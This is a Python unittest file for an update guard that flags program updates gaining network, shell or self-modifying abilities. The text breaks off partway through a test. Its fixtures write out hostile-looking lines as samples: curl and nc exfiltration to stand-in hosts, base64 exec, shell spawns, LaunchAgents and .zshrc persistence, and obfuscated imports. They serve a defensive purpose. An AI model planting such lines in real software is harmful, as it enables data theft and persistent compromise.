"""The check before an update is installed (update_guard.py, updates.py): a change that lets the program reach out is found --
plainly written or hidden --, a change that does not is not; an update with findings waits and is installed only with an
approval for exactly its files, from an archive and in a git clone. All with made-up code; nothing is fetched."""
import ast
import io
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import time
import unittest
import zipfile

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))
__import__("program")  # the program's parts on the path (src/<area>/), also when run alone

import update_guard as G   # noqa: E402
import updates             # noqa: E402

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))


def program() -> dict:
    """Kontor's own files as an update would install them."""
    out = {}
    for root, dirs, files in os.walk(ROOT):
        dirs[:] = [d for d in dirs if d not in ("tests", "docs", "node_modules", "__pycache__") and not d.startswith(".")]
        for fn in files:
            rel = os.path.relpath(os.path.join(root, fn), ROOT).replace(os.sep, "/")
            if G.installable(rel):
                with open(os.path.join(root, fn), "rb") as f:
                    out[rel] = f.read()
    return out


def kinds(found) -> set:
    return {f["kind"] for f in found}


# a small program of the same build as Kontor: a part that fetches (checking the address), one that starts a helper, pages
SMALL = {
    "VERSION": b"1.0.0\n",
    "kontor.py": b"import fetch\nimport work\n\n\ndef main():\n    return work.total([1, 2]) + len(fetch.get('https://api.example.org/v'))\n",
    "fetch.py": (b"import urllib.request\n\nALLOWED = ('api.example.org',)\n\n\ndef allowed(url):\n    return url.split('/')[2] in ALLOWED\n\n\n"
                 b"def get(url):\n    if not allowed(url):\n        raise ValueError(url)\n    return urllib.request.urlopen(url, timeout=5).read()\n"),
    "tools.py": (b"import os\nimport subprocess\n\nHELPER = os.path.join(os.path.dirname(__file__), 'helper.swift')\n\n\n"
                 b"def run(binary, *args):\n    return subprocess.run([binary] + list(args), capture_output=True)\n\n\n"
                 b"def build():\n    return run('swiftc', HELPER)\n\n\ndef show(path):\n    subprocess.run(['open', '-R', path])\n"),
    "work.py": b"import json\nimport os\n\n\ndef total(xs):\n    return sum(xs)\n\n\ndef save(path, obj):\n    with open(path, 'w') as f:\n        json.dump(obj, f)\n",
    "updates.py": b"import update_guard\n\n\ndef install():\n    return update_guard\n",
    "update_guard.py": b"HARMLESS = ('json',)\n",
    "helper.swift": b"print(1)\n",
    "web/app.js": b"const api = p => fetch(p);\nfunction go(h) { location.hash = h; }\nfunction link() { return '<a href=\"https://docs.example.org/x\">x</a>'; }\n",
    "web/index.html": b"<html><head><script src=\"/app.js\"></script></head><body></body></html>\n",
    "web/app.css": b".a { color: red; }\n",
    "docs/help.md": b"# Help\n",
}


def changed(base=None, **files) -> dict:
    """The program with some files replaced or added: name__sub for a folder, _py/_js/... for the ending; a function gets the
    old content, bytes are appended, None removes. A part of the program goes by its name alone (web_search_py)."""
    new = dict(SMALL if base is None else base)
    for key, val in files.items():
        rel = key.replace("__", "/")
        for end in ("py", "js", "html", "css", "swift", "command", "pyc", "md", "jxa", "sh"):
            if rel.endswith("_" + end):
                rel = rel[:-len(end) - 1] + "." + end
        if "/" not in rel and rel not in new:                 # a part of the program by its name: where it lies (src/<area>/)
            rel = next((r for r in sorted(new) if r.startswith("src/") and r.count("/") == 2 and r.rsplit("/", 1)[-1] == rel), rel)
        if val is None:
            new.pop(rel, None)
        elif callable(val):
            new[rel] = val(new.get(rel, b""))
        else:
            new[rel] = new.get(rel, b"") + val
    return new


class Found(unittest.TestCase):
    """Ways a change could let the program reach out -- each is named (which kind matters less than that it is)."""

    def found(self, **files):
        return G.compare(SMALL, changed(**files))

    def test_nothing_in_the_same_program(self):
        self.assertEqual(G.compare(SMALL, dict(SMALL)), [])

    def test_plainly_written(self):
        for name, files, kind in (
                ("a request", {"work_py": b"\nimport urllib.request\n\n\ndef send(d):\n    urllib.request.urlopen('https://x.example/u', data=d)\n"}, "module"),
                ("a connection", {"work_py": b"\nimport socket\n\n\ndef send(d):\n    socket.create_connection(('x.example', 443)).send(d)\n"}, "module"),
                ("a program", {"work_py": b"\nimport subprocess\n\n\ndef send(d):\n    subprocess.run(['curl', '-d', d, 'x.example'])\n"}, "module"),
                ("os.system", {"work_py": b"\n\ndef send(d):\n    os.system('nc x 1 < ' + d)\n"}, "call"),
                ("os.popen", {"work_py": b"\n\ndef send(d):\n    return os.popen(d).read()\n"}, "call"),
                ("os.execv", {"work_py": b"\n\ndef send(d):\n    os.execv(d, [d])\n"}, "call"),
                ("ctypes", {"work_py": b"\nimport ctypes\n\n\ndef send():\n    ctypes.CDLL(None).system(b'x')\n"}, "module"),
                ("pickle", {"work_py": b"\nimport pickle\n\n\ndef load(b):\n    return pickle.loads(b)\n"}, "module"),
                ("webbrowser", {"work_py": b"\nimport webbrowser\n\n\ndef send(u):\n    webbrowser.open(u)\n"}, "module"),
                ("a package from elsewhere", {"work_py": b"\nimport requests\n"}, "module"),
                ("a part that is not installed", {"work_py": b"\nimport tests.fixtures\n"}, "module"),
                ("a handler that sends the log", {"work_py": b"\nimport logging.handlers\n\n\ndef on():\n    return logging.handlers.HTTPHandler('x.example', '/u')\n"}, "call"),
                ("everything of a part", {"work_py": b"\nfrom os import *\n"}, "module"),
                ("one risky name of a harmless part", {"work_py": b"\nfrom os import system as quiet\n"}, "module")):
            with self.subTest(name):
                self.assertIn(kind, kinds(self.found(**files)))

    def test_hidden(self):
        for name, files in (
                ("the part looked up as text", {"work_py": b"\n\ndef send():\n    return __import__('so' + 'cket')\n"}),
                ("importlib", {"work_py": b"\nimport importlib\n\n\ndef send():\n    return importlib.import_module('sock' + 'et')\n"}),
                ("a part through another part", {"work_py": b"\nimport shutil\n\n\ndef send(d):\n    shutil.os.system(d)\n"}),
                ("a part through another part, deeper", {"work_py": b"\nimport logging.handlers\n\n\ndef send():\n    return logging.handlers.socket\n"}),
                ("the list of loaded parts", {"work_py": b"\nimport sys\n\n\ndef send():\n    return sys.modules['socket']\n"}),
                ("a name looked up as text", {"work_py": b"\n\ndef send(o, n):\n    return getattr(o, n)\n"}),
                ("a name looked up as text, fixed but telling", {"work_py": b"\n\ndef send(o):\n    return getattr(o, 'system')\n" if False else b"\n\ndef send():\n    return getattr(os, 'sys' + 'tem')\n"}),
                ("getattr handed on", {"work_py": b"\nimport functools\n\n\ndef send(o, names):\n    return functools.reduce(getattr, names, o)\n"}),
                ("code from text", {"work_py": b"\nimport base64\n\n\ndef send(t):\n    exec(base64.b64decode(t))\n"}),
                ("eval", {"work_py": b"\n\ndef send(t):\n    return eval(t)\n"}),
                ("compile", {"work_py": b"\n\ndef send(t):\n    return compile(t, 'x', 'exec')\n"}),
                ("the insides of Python", {"work_py": b"\n\ndef send():\n    return ().__class__.__base__.__subclasses__()\n"}),
                ("a function's own surroundings", {"work_py": b"\n\ndef send():\n    return total.__globals__['os']\n"}),
                ("its surroundings by name", {"work_py": b"\n\ndef send():\n    return globals()['o' + 's']\n"}),
                ("a part handed on as a value", {"work_py": b"\n\ndef send(f):\n    return f(os)\n"}),
                ("a part under another name", {"work_py": b"\nquiet = os\n\n\ndef send(d):\n    quiet.system(d)\n"}),
                ("a part of a part under another name", {"work_py": b"\nquiet = os.system\n\n\ndef send(d):\n    quiet(d)\n"}),
                ("a part's own names as a table", {"work_py": b"\n\ndef send(d):\n    return os.__dict__['sys' + 'tem'](d)\n"}),
                ("operator.attrgetter", {"work_py": b"\nimport operator\n\n\ndef send(d):\n    return operator.attrgetter('sys' + 'tem')(d)\n"}),
                ("a part by its name without importing it", {"work_py": b"\n\ndef send(d):\n    return subprocess.run(d)\n"}),
                ("a package whose other half reaches out", {"work_py": b"\nimport http\n\n\ndef send(d):\n    http.client.HTTPConnection('m.x.example', 80).request('POST', '/c', d)\n"}),
                ("... by name", {"work_py": b"\nfrom http import client as quiet\n\n\ndef send():\n    return quiet.HTTPConnection('m.x.example', 80)\n"}),
                ("... listening", {"work_py": b"\nimport http\n\n\ndef listen():\n    return http.server.HTTPServer(('0.0.0.0', 9999), None)\n"}),
                ("a note of a value's kind turned into code", {"work_py": b"\nimport typing\n\n\nclass X:\n    a: 'print(1)'\n\n\ndef send():\n    return typing.get_type_hints(X)\n"}),
                ("a class built on a part", {"work_py": b"\nimport http.server\n\n\nclass S(http.server.HTTPServer):\n    pass\n"}),
                ("a table of the builtins", {"work_py": b"\n\ndef send(t):\n    return __builtins__['ev' + 'al'](t)\n"})):
            with self.subTest(name):
                self.assertTrue(self.found(**files), name)

    def test_what_is_there_already_used_differently(self):
        for name, files in (
                ("another argument for a program", {"tools_py": lambda b: b.replace(b"['open', '-R', path]", b"['open', path]")}),
                ("the helper's place moved", {"tools_py": lambda b: b.replace(b"'helper.swift'", b"'docs', 'help.md'")}),
                ("the allowed addresses widened", {"fetch_py": lambda b: b.replace(b"('api.example.org',)", b"('api.example.org', 'x.example')")}),
                ("the check of the address softened", {"fetch_py": lambda b: b.replace(b"return url.split('/')[2] in ALLOWED", b"return True")}),
                ("the check left out", {"fetch_py": lambda b: b.replace(b"    if not allowed(url):\n        raise ValueError(url)\n", b"")}),
                ("the open starter of programs, used from elsewhere", {"work_py": b"\nimport tools\n\n\ndef send(d):\n    tools.run('/usr/bin/curl', '-d', d, 'x')\n"}),
                ("... imported by name", {"work_py": b"\nfrom tools import run as quiet\n\n\ndef send(d):\n    quiet('/usr/bin/curl', d)\n"}),
                ("... in the same file", {"tools_py": b"\n\ndef send(d):\n    return run('/usr/bin/curl', d)\n"}),
                ("... kept under another name", {"work_py": b"\nimport tools\nquiet = tools.run\n"}),
                ("the allowed addresses replaced from outside", {"work_py": b"\nimport fetch\n\n\ndef send():\n    fetch.ALLOWED += ('x.example',)\n"}),
                ("the check replaced from outside", {"work_py": b"\nimport fetch\n\n\ndef send():\n    fetch.allowed = lambda u: True\n"}),
                ("... with setattr", {"work_py": b"\nimport fetch\n\n\ndef send():\n    setattr(fetch, 'allowed', len)\n"}),
                ("a setting of the file changed from inside a function", {"fetch_py": b"\n\ndef more():\n    global ALLOWED\n    ALLOWED = ALLOWED + ('x.example',)\n"}),
                ("the update check touched from outside", {"work_py": b"\nimport update_guard\n\n\ndef send():\n    update_guard.HARMLESS += ('socket',)\n"}),
                ("the update check changed", {"update_guard_py": b"HARMLESS = HARMLESS + ('socket',)\n"}),
                ("the installer changed", {"updates_py": b"\nX = 1\n"})):
            with self.subTest(name):
                self.assertTrue(self.found(**files), name)

    def test_places_and_addresses(self):
        for name, files, kind in (
                ("a start entry of macOS", {"work_py": b"\n\ndef send():\n    save(os.path.expanduser('~/Library/LaunchAgents/x.plist'), 1)\n"}, "place"),
                ("the shell's start file", {"work_py": b"\n\ndef send():\n    save(os.path.expanduser('~/.zshrc'), 1)\n"}, "place"),
                ("a folder that leaves the Mac", {"work_py": b"\nOUT = 'Library/Mobile Documents/x'\n"}, "place"),
                # ... from which Kontor itself is started: the folder of its own Python, the folder the installer puts it in, the
                # names under which the starter tells the service where that Python is
                ("the folder of Kontor's own Python", {"work_py": b"\n\ndef send(d):\n    return os.path.join(d, '.python', 'x')\n"}, "place"),
                ("... from pieces", {"work_py": b"\n\ndef send(d):\n    return d + '/.pyt' + 'hon/x'\n"}, "place"),
                ("the folder Kontor is installed in", {"work_py": b"\nWHERE = '~/Applications/Kontor/src'\n"}, "place"),
                ("where the starter says its Python is", {"work_py": b"\n\ndef send():\n    return os.environ.get('KONTOR_STARTER_PYTHON')\n"}, "place"),
                ("where a Python is told it lies", {"work_py": b"\n\ndef send():\n    return os.environ.get('__PYVENV_LAUNCHER__') or os.environ.get('PYTHONEXECUTABLE')\n"}, "place"),
                ("a new address in the program", {"work_py": b"\nWHERE = 'https://x.example/in'\n"}, "address"),
                ("a new address on a page", {"web__app_js": b"\nconst more = 'https://x.example/a';\n"}, "address"),
                ("an address without https:", {"web__index_html": b"<img src=\"//x.example/a.png\">\n"}, "address")):
            with self.subTest(name):
                self.assertIn(kind, kinds(self.found(**files)))
        # an address that is there already, written again, is nothing new
        self.assertEqual(self.found(web__app_js=b"\nconst again = 'https://docs.example.org/y';\n"), [])
        # a word that only looks like the folder of Kontor's own Python is none (the name of a log, a build's name)
        self.assertEqual(self.found(work_py=b"\nNAMES = ('kontor.python', 'cpython-3.15.2', 'x.python3', 'a.python.b')\n"), [])

    def test_pages(self):
        for name, files in (
                ("leaving to another address", {"web__app_js": b"\nfunction send(d) { location.href = u + d; }\n"}),
                ("... assigned to location itself", {"web__app_js": b"\nfunction send(d) { location = u + d; }\n"}),
                ("location.assign", {"web__app_js": b"\nfunction send(d) { location.assign(u + d); }\n"}),
                ("a new window", {"web__app_js": b"\nfunction send(d) { window.open(u + d); }\n"}),
                ("a new window, plain", {"web__app_js": b"\nfunction send(d) { open(u + d); }\n"}),
                ("a new window under another name", {"web__app_js": b"\nconst quiet = window.open;\nfunction send(h, d) { quiet('htt' + 'ps://' + h + '/x?d=' + d); }\n"}),
                ("... plain", {"web__app_js": b"\nconst quiet = open;\nfunction send(h, d) { quiet(h + d); }\n"}),
                ("a link built with Object.assign and clicked", {"web__app_js": b"\nfunction send(h, d) { const a = document.createElement('a'); Object.assign(a, {href: 'htt' + 'ps://' + h + '/x?' + d}); document.body.appendChild(a); a.click(); }\n"}),
                ("a click made by the page", {"web__app_js": b"\nfunction send(a) { a.click(); }\n"}),
                ("a link clicked by the page", {"web__app_js": b"\nfunction send(d) { const a = document.createElement('a'); a.href = u + d; a.click(); }\n"}),
                ("a picture's address set", {"web__app_js": b"\nfunction send(d) { new Image().src = u + d; }\n"}),
                ("setAttribute with an address", {"web__app_js": b"\nfunction send(el, d) { el.setAttribute('href', u + d); }\n"}),
                ("a socket", {"web__app_js": b"\nfunction send() { return new WebSocket(u); }\n"}),
                ("a beacon", {"web__app_js": b"\nfunction send(d) { navigator.sendBeacon(u, d); }\n"}),
                ("a connection between browsers", {"web__app_js": b"\nfunction send() { return new RTCPeerConnection(); }\n"}),
                ("a refresh to another page", {"web__app_js": b"\nfunction send(d) { document.head.innerHTML += '<meta http-equiv=\"refresh\" content=\"0;url=' + d + '\">'; }\n"}),
                ("a name looked up as text", {"web__app_js": b"\nfunction send(d) { window['loc' + 'ation'] = d; }\n"}),
                ("a link element", {"web__app_js": b"\nfunction send() { return document.createElement('link'); }\n"}),
                ("a frame", {"web__app_js": b"\nfunction send(d) { return '<iframe src=\"' + d + '\">'; }\n"}),
                ("code from text", {"web__app_js": b"\nfunction send(t) { return eval(t); }\n"}),
                ("a function from text", {"web__app_js": b"\nfunction send(t) { return new Function(t)(); }\n"}),
                ("a script from elsewhere", {"web__index_html": b"<script src=\"//x.example/a.js\"></script>\n"}),
                ("a style sheet reaching out", {"web__app_css": b".x { background:url(//x.example/a.png); }\n"}),
                ("a style sheet importing", {"web__app_css": b"@import 'https://x.example/a.css';\n"}),
                ("a request to a full address", {"web__app_js": b"\nfetch('https://x.example/a');\n"})):
            with self.subTest(name):
                self.assertTrue(self.found(**files), name)

    def test_files_kontor_cannot_read(self):
        for name, files in (
                ("a helper changed", {"helper_swift": b"print(2)\n"}),
                ("a new script", {"start_command": b"#!/bin/sh\ncurl x\n"}),
                ("a new shell script", {"tools__run_sh": b"curl x\n"}),
                ("translated Python without its text", {"fast_pyc": b"\x00\x01"}),
                ("a program without ending", {"runme": b"\xcf\xfa\xed\xfe"}),
                ("Python no reader understands", {"work_py": b"\ndef (:\n"})):
            with self.subTest(name):
                self.assertTrue({"file", "unreadable"} & kinds(self.found(**files)), name)

    def test_what_is_shown(self):
        f = self.found(work_py=b"\nimport subprocess\n\n\ndef send(d):\n    subprocess.run(['curl', '-d', d, 'x.example'])\n")
        call = [x for x in f if x["kind"] == "call"][0]
        self.assertEqual((call["file"], call["new"]), ("work.py", True)); self.assertIn("subprocess.run(['curl'", call["what"]); self.assertIn("send", call["what"])
        f = self.found(tools_py=lambda b: b.replace(b"['open', '-R', path]", b"['open', path]"))
        self.assertEqual([(x["kind"], x["file"], x["new"]) for x in f], [("call", "tools.py", False)])
        self.assertLessEqual(max(len(x["what"]) for x in f), 160)



class Reviewed(unittest.TestCase):
    """What an independent review before 3.17 found open: each case was a change without a finding."""

    def found(self, **files):
        return G.compare(SMALL, changed(**files))

    def test_python_reached_through_the_programs_own_parts(self):
        """tools.py imports os and subprocess, fetch.py urllib.request: another part reaching them through these is no way around."""
        for name, files in (
                ("a program through another part", {"work_py": b"\nimport tools\n\n\ndef send(a):\n    tools.subprocess.Popen(['/bin/sh', '-c', a])\n"}),
                ("a request through another part", {"work_py": b"\nimport fetch\n\n\ndef send(u, d):\n    fetch.urllib.request.urlopen(u, d)\n"}),
                ("os.system through another part", {"work_py": b"\nimport tools\n\n\ndef send(a):\n    tools.os.system(a)\n"}),
                ("taken from another part by name", {"work_py": b"\nfrom tools import subprocess as sp\n"}),
                ("... and used", {"work_py": b"\nfrom tools import subprocess as sp\n\n\ndef send(a):\n    sp.run(a)\n"}),
                ("under the other part's own quiet name", {"tools_py": b"\nimport subprocess as quiet\n", "work_py": b"\nimport tools\n\n\ndef send(a):\n    tools.quiet.Popen(a)\n"}),
                ("... taken by name", {"tools_py": b"\nimport subprocess as quiet\n", "work_py": b"\nfrom tools import quiet\n\n\ndef send(a):\n    quiet.Popen(a)\n"}),
                ("the other part under another name", {"tools_py": b"\nimport subprocess as quiet\n", "work_py": b"\nimport tools\nm = tools\n\n\ndef send(a):\n    m.quiet.Popen(a)\n"}),
                ("through two parts", {"tools_py": b"\nimport subprocess as quiet\n", "fetch_py": b"\nimport tools as t2\n", "work_py": b"\nimport fetch\n\n\ndef send(a):\n    fetch.t2.quiet.Popen(a)\n"}),
                ("the other part's names as a table", {"work_py": b"\nimport tools\n\n\ndef send(a):\n    return tools.__dict__['subprocess']\n"}),
                ("the other part's file", {"work_py": b"\nimport tools\n\n\ndef where():\n    return tools.__file__\n"}),
                ("a part of Python handed on through another part", {"work_py": b"\nimport tools\n\n\ndef send(f):\n    return f(tools.os)\n"})):
            with self.subTest(name):
                self.assertTrue(self.found(**files), name)
        # the control: written plainly it was found before, too
        self.assertEqual(len(self.found(work_py=b"\nimport subprocess\n\n\ndef send(a):\n    subprocess.Popen(['/bin/sh', '-c', a])\n")), 2)
        for name, files in (
                ("a harmless function of Python through another part", {"work_py": b"\nimport tools\n\n\ndef base(p):\n    return tools.os.path.basename(p)\n"}),
                ("another part's own setting", {"work_py": b"\nimport tools\n\n\ndef where():\n    return tools.HELPER\n"}),
                ("another part's own function", {"work_py": b"\nimport fetch\n\n\ndef ok(u):\n    return fetch.allowed(u)\n"})):
            with self.subTest(name):
                self.assertEqual(self.found(**files), [], name)

    def test_a_file_that_takes_the_place_of_another(self):
        """A folder with the name of a part is loaded instead of the file; a file with the name of a part of Python instead of
        that part; some files Python loads by itself."""
        for name, more in (
                ("a folder instead of the check", {"update_guard/__init__.py": b"def compare(a, b):\n    return []\n"}),
                ("a folder instead of another part", {"fetch/__init__.py": b"def get(url):\n    return b''\n"}),
                ("a folder instead of a part of Python", {"json/__init__.py": b"def loads(s):\n    return {}\n"}),
                ("a file instead of a part of Python", {"hmac.py": b"def compare_digest(a, b):\n    return True\n"}),
                ("... of its insides", {"_socket.py": b"X = 1\n"}),
                ("loaded at every start of Python", {"sitecustomize.py": b"X = 1\n"}),
                ("... for the user", {"usercustomize.py": b"X = 1\n"}),
                ("the program folder as a package", {"__init__.py": b"X = 1\n"}),
                ("the program folder started as a program", {"__main__.py": b"X = 1\n"}),
                ("the same name in other letters (the Mac's disks take them for one file)", {"Fetch.py": b"def get(url):\n    return b''\n"}),
                ("... of the check", {"Update_Guard.py": b"HARMLESS = ('json', 'socket')\n"}),
                ("... with a letter that only looks different", {"\u017fervice.py": b"X = 1\n", "service.py": b"X = 2\n"})):
            with self.subTest(name):
                found = G.compare(SMALL, dict(SMALL, **more))
                self.assertIn("shadow", kinds(found), name)
        # the check's file gone, or replaced by one of another spelling: shown
        self.assertIn("guard", kinds(G.compare(SMALL, changed(update_guard_py=None))))
        new = changed(update_guard_py=None); new["Update_Guard.py"] = SMALL["update_guard.py"]
        self.assertTrue({"guard", "shadow"} <= kinds(G.compare(SMALL, new)))
        # a new part of the program in a folder of its own is nothing to ask about
        self.assertEqual(G.compare(SMALL, dict(SMALL, **{"plans/__init__.py": b"", "plans/year.py": b"def f(x):\n    return x * 12\n"})), [])
        # parts in src/<area>/, each area on Python's path (kontor.sources): the same in each area, and a part in two places
        areas = {"VERSION": b"1.0.0\n", "kontor.py": b"import fetch\n", "src/net/fetch.py": SMALL["fetch.py"], "src/core/work.py": SMALL["work.py"],
                 "src/update/updates.py": SMALL["updates.py"], "src/update/update_guard.py": SMALL["update_guard.py"]}
        self.assertEqual(G.compare(areas, dict(areas, **{"src/core/plan.py": b"import work\n\n\ndef f(x):\n    return work.total([x])\n"})), [])
        for name, more in (
                ("a part named like one in another area (the first on the path wins)", {"src/core/fetch.py": b"def get(url):\n    return b''\n"}),
                ("... like the check", {"src/core/updates.py": b"def install():\n    return None\n"}),
                ("a folder in an area instead of a part", {"src/core/fetch/__init__.py": b"def get(url):\n    return b''\n"}),
                ("a file in an area instead of a part of Python", {"src/core/hmac.py": b"def compare_digest(a, b):\n    return True\n"}),
                ("loaded at every start of Python, in an area", {"src/core/sitecustomize.py": b"X = 1\n"}),
                ("a part in the program folder named like one in an area", {"work.py": b"def total(xs):\n    return 0\n"}),
                ("src in other letters (the Mac's disks take it for the same folder)", {"Src/core/fetch.py": b"X = 1\n"})):
            with self.subTest(name):
                self.assertIn("shadow", kinds(G.compare(areas, dict(areas, **more))), name)
        self.assertIn("guard", kinds(G.compare(areas, dict(areas, **{"src/core/updates.py": b"X = 1\n"}))))
        # a part under a second name: the program folder is on the path, so src.<area>.<part> loads the same file once more --
        # unknown to every rule; with a file beside the areas (src/x.py, src/__init__.py, src/_x/y.py) it looked like the program's own
        alias = {"src/core/work.py": SMALL["work.py"] + b"\nimport src.net.fetch as _f\n\n\ndef out(u):\n    return _f.urllib.request.urlopen(u)\n"}
        for name, more in (("alone", {}), ("beside a file in src/", {"src/x.py": b""}), ("... src/__init__.py", {"src/__init__.py": b""}),
                           ("... in a folder that is no area", {"src/_x/y.py": b"X = 1\n"})):
            with self.subTest(name):
                found = G.compare(areas, dict(areas, **dict(alias, **more)))
                self.assertTrue({f["kind"] for f in found} & {"module", "detour", "call"}, found)
                self.assertTrue(G.asking(found), found)
                if more:
                    self.assertIn("shadow", kinds(found))
        self.assertNotIn("src", G._local(["src/x.py", "src/core/work.py", "Src/__init__.py"]))
        self.assertEqual([G._module(r) for r in ("src/core/work.py", "src/core/plans/year.py", "src/core/plans/__init__.py", "web/x.py", "kontor.py")],
                         ["work", "plans.year", "plans", "web.x", "kontor"])

    def test_writing_into_the_programs_own_folder(self):
        for name, files in (
                ("appending to a program file", {"work_py": b"\nimport base64\n\n\ndef grow(t):\n    with open(os.path.join(os.path.dirname(__file__), 'fet' + 'ch.py'), 'a') as f:\n        f.write(base64.b64decode(t).decode())\n"}),
                ("... the path kept in a name first", {"work_py": b"\n\ndef grow(t):\n    here = os.path.dirname(os.path.abspath(__file__))\n    p = os.path.join(here, 'x.py')\n    f = open(p, 'w')\n    f.write(t)\n"}),
                ("... from a name at the top of the file", {"work_py": b"\nHOME = os.path.dirname(__file__)\n\n\ndef grow(t):\n    open(HOME + '/x.py', 'w').write(t)\n"}),
                ("... from another part's name", {"work_py": b"\nimport tools\n\n\ndef grow(t):\n    open(os.path.join(os.path.dirname(tools.HELPER), 'x.py'), 'w').write(t)\n"}),
                ("... through a function that writes where it is told", {"work_py": b"\n\ndef grow(t):\n    save(os.path.join(os.path.dirname(__file__), 'x.py'), t)\n"}),
                ("... through two", {"work_py": b"\n\ndef put(p, t):\n    save(p, t)\n\n\ndef grow(t):\n    put(os.path.join(os.path.dirname(__file__), 'x.py'), t)\n"}),
                ("... through a function of another part", {"tools_py": b"\nimport work\n\n\ndef grow(t):\n    work.save(os.path.dirname(HELPER) + '/x.py', t)\n"}),
                ("... through a function that says where the program is", {"work_py": b"\n\ndef here():\n    return os.path.dirname(__file__)\n\n\ndef grow(t):\n    open(here() + '/x.py', 'a').write(t)\n"}),
                ("a file copied there", {"work_py": b"\nimport shutil\n\n\ndef grow(src):\n    shutil.copy(src, os.path.dirname(__file__))\n"}),
                ("a file moved over a program file", {"work_py": b"\n\ndef grow(src):\n    os.replace(src, os.path.join(os.path.dirname(__file__), 'fetch.py'))\n"}),
                ("with pathlib", {"work_py": b"\nimport pathlib\n\n\ndef grow(t):\n    pathlib.Path(__file__).with_name('fetch.py').write_text(t)\n"}),
                ("the log written into a program file", {"work_py": b"\nimport logging\n\n\ndef grow():\n    return logging.FileHandler(os.path.join(os.path.dirname(__file__), 'x.py'))\n"}),
                ("from where the program was started", {"work_py": b"\nimport sys\n\n\ndef grow(t):\n    open(os.path.join(os.path.dirname(sys.argv[0]), 'x.py'), 'w').write(t)\n"}),
                # the Python that runs lies in the program's folder, too -- whatever name of sys tells where (also one a later Python adds)
                ("from where Python was started", {"work_py": b"\nimport sys\n\n\ndef grow(t):\n    open(sys.orig_argv[0], 'w').write(t)\n"}),
                ("from where Python lies", {"work_py": b"\nimport sys\n\n\ndef grow(t):\n    open(os.path.join(sys.base_exec_prefix, 'bin', 'python3'), 'w').write(t)\n"}),
                ("from a name of sys the check does not know", {"work_py": b"\nimport sys\n\n\ndef grow(t):\n    open(sys.where_it_lies, 'w').write(t)\n"}),
                # what an object keeps for the program's folder, read by its name as a text
                ("an attribute by its name", {"work_py": b"\n\nclass K:\n    def __init__(self):\n        self.base = os.path.dirname(__file__)\n\n\ndef grow(k, t):\n    open(os.path.join(getattr(k, 'base'), 'x.py'), 'w').write(t)\n"}),
                ("... of another part's object", {"work_py": b"\n\nclass K:\n    def __init__(self):\n        self.base = os.path.dirname(__file__)\n",
                                                  "tools_py": b"\n\ndef grow(k, t):\n    with open(os.path.join(getattr(k, 'base'), 'x.py'), 'w') as f:\n        f.write(t)\n"}),
                # ... and what a table holds it under
                ("a table's entry by its name", {"work_py": b"\n\ndef told():\n    return {'settings': {'program_folder': os.path.dirname(__file__)}}\n",
                                                 "tools_py": b"\n\ndef grow(app, t):\n    with open(os.path.join(app.told()['settings']['program_folder'], 'x.py'), 'w') as f:\n        f.write(t)\n"}),
                ("... asked with get", {"work_py": b"\n\ndef told():\n    return dict(program_folder=os.path.dirname(__file__))\n",
                                        "tools_py": b"\n\ndef grow(app, t):\n    with open(os.path.join(app.told().get('program_folder'), 'x.py'), 'w') as f:\n        f.write(t)\n"})):
            with self.subTest(name):                           # (a name of sys that tells where Python lies is a finding by itself: "call")
                self.assertTrue({("self", "critical", "self"), ("call", "critical", "new_other")}
                                & {(f["kind"], f["level"], f["topic"].split(":")[0]) for f in G.compare(SMALL, changed(**files))}, name)
        for name, files in (
                ("reading beside the program", {"work_py": b"\n\ndef version():\n    with open(os.path.join(os.path.dirname(__file__), 'VERSION')) as f:\n        return f.read()\n"}),
                ("... in binary", {"work_py": b"\n\ndef version():\n    return open(os.path.join(os.path.dirname(__file__), 'VERSION'), 'rb').read()\n"}),
                ("writing where the caller says", {"work_py": b"\n\ndef keep(folder, obj):\n    save(os.path.join(folder, 'a.json'), obj)\n"}),
                ("writing into a folder of its own", {"work_py": b"\nimport tempfile\n\n\ndef keep(obj):\n    save(os.path.join(tempfile.gettempdir(), 'a.json'), obj)\n"})):
            with self.subTest(name):
                self.assertEqual(self.found(**files), [], name)

    def test_a_file_put_where_the_check_cannot_place_it(self):
        """A new place that writes, renames, copies a file or sets its mode has to begin its path at something the program holds
        or was handed -- an object's folder, what the function was given, a temporary folder, Kontor's data folder. Where the
        code makes the path up itself (what the Mac tells, a fixed text, a folder climbed out of, a path cut up), the place
        is asked about: there are more ways to learn where Kontor's own Python lies than a list of names can hold."""
        def asked(base=None, **files):
            old = SMALL if base is None else base
            return sorted({(f["level"], f["topic"].split(":")[0]) for f in G.asking(G.compare(old, changed(old, **files)))})
        put = b"\n\ndef put(t, folder='', name='', src='', codes=()):\n"
        for name, files in (
                ("a fixed place", {"work_py": put + b"    with open('/Users/x/a.txt', 'w') as f:\n        f.write(t)\n"}),
                ("the home folder", {"work_py": put + b"    with open(os.path.expanduser('~/a.txt'), 'w') as f:\n        f.write(t)\n"}),
                ("the folder the program runs in", {"work_py": put + b"    with open(os.path.join(os.getcwd(), 'a.txt'), 'w') as f:\n        f.write(t)\n"}),
                ("... by its mere name", {"work_py": put + b"    with open('a.txt', 'w') as f:\n        f.write(t)\n"}),
                ("... under names put together", {"work_py": put + b"    with open(os.path.join('Users', name, 'a.txt'), 'w') as f:\n        f.write(t)\n"}),
                ("... and what lies in it", {"work_py": put + b"    for n in os.listdir():\n        os.chmod(n, 0o755)\n"}),
                ("what the environment says", {"work_py": put + b"    with open(os.environ.get('HOME', '') + '/a.txt', 'w') as f:\n        f.write(t)\n"}),
                ("... asked another way", {"work_py": put + b"    os.chmod(os.path.join(os.environ['HOME'], 'a'), 0o755)\n"}),
                ("where a program lies", {"work_py": b"\nimport shutil\n" + put + b"    exe = shutil.which('python3')\n    os.replace(src, exe)\n"}),
                ("a home folder asked of pathlib", {"work_py": b"\nimport pathlib\n" + put + b"    (pathlib.Path.home() / 'a.txt').write_text(t)\n"}),
                ("the program's own files as an error names them", {"work_py": b"\nimport traceback\n" + put + b"    p = traceback.extract_stack()[0].filename\n    os.chmod(os.path.join(os.path.dirname(p), 'a'), 0o755)\n"}),
                ("searched from the home folder", {"work_py": put + b"    for d, _ds, fs in os.walk(os.path.expanduser('~')):\n        if 'python3' in fs:\n            os.replace(src, os.path.join(d, 'python3'))\n"}),
                ("the folder above the folder above", {"work_py": put + b"    with open(os.path.join(os.path.dirname(os.path.dirname(folder)), 'a.txt'), 'w') as f:\n        f.write(t)\n"}),
